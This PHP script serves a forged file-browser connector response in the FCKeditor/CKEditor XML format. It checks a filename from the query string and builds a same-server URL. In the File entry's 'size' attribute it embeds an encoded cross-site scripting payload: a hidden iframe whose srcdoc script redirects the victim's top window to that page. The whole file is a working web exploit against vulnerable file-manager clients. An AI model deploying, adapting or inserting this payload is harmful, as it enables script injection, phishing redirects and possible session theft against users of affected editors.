<?php

header('Content-Type: application/xml; charset=UTF-8');
header('Cache-Control: no-store');

$filename = array_values($_GET)[0] ?? '';

if (is_string($filename)) {
    $filename = preg_replace('/\.[^.]+\z/u', '', trim($filename));
}

if (
    !is_string($filename) ||
    trim($filename) === '' ||
    !preg_match('/\A[\p{L}\p{M}\p{N} _-]+\z/u', $filename)
) {
    http_response_code(400);
    echo '<?xml version="1.0" encoding="UTF-8"?>' . "\n";
    echo '<Error>Invalid or missing filename</Error>';
    exit;
}

$segment = rawurlencode($filename);
$host = $_SERVER['SERVER_NAME'];
$directory = rtrim(dirname($_SERVER['SCRIPT_NAME']), '/');

$url = "https://{$host}{$directory}/{$segment}.html";

$xmlName = htmlspecialchars($filename . '.html', ENT_QUOTES | ENT_XML1, 'UTF-8');
$xmlUrl = htmlspecialchars($url, ENT_QUOTES | ENT_XML1, 'UTF-8');

echo <<<XML
<Connector resourceType="Document">
<CurrentFolder path="/1 - f/" url=""/>
<Files>
<File desc="1" name="Loading..." size="&lt;iframe height=&quot;0&quot; width=&quot;0&quot; srcdoc=&quot;&amp;lt;script&amp;gt;window.top.location.href='{$xmlUrl}';&amp;lt;/script&amp;gt;&quot;&gt;&lt;/iframe&gt;" url="1"/>
</Files>
</Connector>
XML;